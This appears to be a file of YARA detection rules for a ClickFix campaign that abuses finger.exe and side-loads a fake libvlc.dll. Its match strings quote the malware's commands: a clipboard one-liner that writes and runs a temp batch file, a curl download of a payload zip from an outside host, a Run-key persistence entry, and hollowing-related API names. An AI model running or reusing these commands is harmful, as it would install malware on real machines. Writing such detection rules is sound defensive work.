/*
 * Detection rules for the finger.exe LOLBin -> VLC-sideload chain
 * analysed in this repository.
 *
 * All rules are intentionally narrow: they target the technique and exact
 * strings observed, not the whole family of VLC-sideload loaders.
 * Validate them against your own clean corpus before deploying.
 */

rule FingerClickFix_OneLiner_Clipboard
{
    meta:
        description = "ClickFix Press-Enter clipboard: cmd /c finger LOLBin to %TEMP%\\s.cmd"
        author      = "browser-page-tasks-analysis / 2_finger_vlc_sideload"
        reference   = "https://github.com/hirusha-adi/browser-page-tasks-analysis/tree/main/2_finger_vlc_sideload"
        technique   = "T1059.003 (cmd), T1105 (ingress), T1218 (finger LOLBin)"

    strings:
        $comspec     = "%comspec%"                             ascii wide nocase
        $set_v       = "set v="                                 ascii wide nocase
        $for_fing    = "for %i in (%windir%\\system32\\fing"  ascii wide nocase
        $subst       = "%v:_=.%"                               ascii wide nocase
        $out         = ">%temp%\\s.cmd"                       ascii wide nocase
        $start       = "start /min %temp%\\s.cmd"             ascii wide nocase
        $press       = "Press Enter"                           ascii wide

    condition:
        all of ($comspec, $for_fing, $subst, $out, $start) and
        2 of ($set_v, $press)
}


rule FingerClickFix_Stage2_Batch
{
    meta:
        description = "Stage-2 batch delivered by finger server: VLC side-load installer"
        author      = "browser-page-tasks-analysis / 2_finger_vlc_sideload"
        technique   = "T1547.001 (Run key), T1574.002 (DLL side-loading)"

    strings:
        $h1 = "@echo off"                                                        ascii
        $h2 = "set \"P=%APPDATA%\\sysdrv\""                                      ascii
        $h3 = "curl -sL -o \"%P%\\v.zip\" https://1egrbt.com/qwe/storage6.zip"   ascii
        $h4 = "tar -xf \"%P%\\v.zip\" -C \"%P%\""                                ascii
        $h5 = "if not exist \"%P%\\vlc.exe\" goto :fail"                         ascii
        $h6 = "if not exist \"%P%\\libvlc.dll\" goto :fail"                      ascii
        $h7 = "/v VideoLANCache /t REG_SZ"                                       ascii
        $h8 = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"          ascii

    condition:
        filesize < 4KB and 5 of them
}


rule FakeVideoLAN_libvlc_dll_Dropper
{
    meta:
        description = "Fake libvlc.dll: spoofed VideoLAN metadata, 19 stub exports matching vlc.exe imports, process-hollowing surface"
        author      = "browser-page-tasks-analysis / 2_finger_vlc_sideload"
        sha256      = "1c1edc473e3dca79519c09ffa9354e414955c8e98a633428d1d5fe4b1a050fa0"
        technique   = "T1574.002, T1055.012 (Process Hollowing)"

    strings:
        // "Copyright В©" in UTF-16LE: Cyrillic letter VE (U+0412) followed by © (U+00A9).
        // The В is the artefact of CP1251-to-UTF-8-to-UTF-16 double-encoding on the build host.
        $mojibake = { 43 00 6F 00 70 00 79 00 72 00 69 00 67 00 68 00 74 00 20 00 12 04 A9 00 }

        // Exact stub exports vlc.exe needs (DLL exports only 19 symbols total)
        $ex1 = "libvlc_add_intf"         ascii
        $ex2 = "libvlc_new"              ascii
        $ex3 = "libvlc_playlist_play"    ascii
        $ex4 = "libvlc_set_app_id"       ascii
        $ex5 = "libvlc_set_user_agent"   ascii
        $ex6 = "libvlc_wait"             ascii
        $ex7 = "libvlc_set_exit_handler" ascii

        // Hollowing-flavour stack strings resolved via GetProcAddress
        $api1 = "NtAllocateVirtualMemory"      ascii
        $api2 = "AddVectoredExceptionHandler"  ascii
        $api3 = "GetThreadContext"             ascii
        $api4 = "SetThreadContext"             ascii

        // LOLBin hollow-target reference
        $tgt  = "App Paths\\CMMGR32.EXE"       ascii wide nocase

        // VideoLAN spoof
        $vl   = "VideoLAN"                     wide

    condition:
        uint16(0) == 0x5A4D and
        filesize < 4MB and
        $vl and
        4 of ($ex*) and
        2 of ($api*) and
        1 of ($mojibake, $tgt)
}
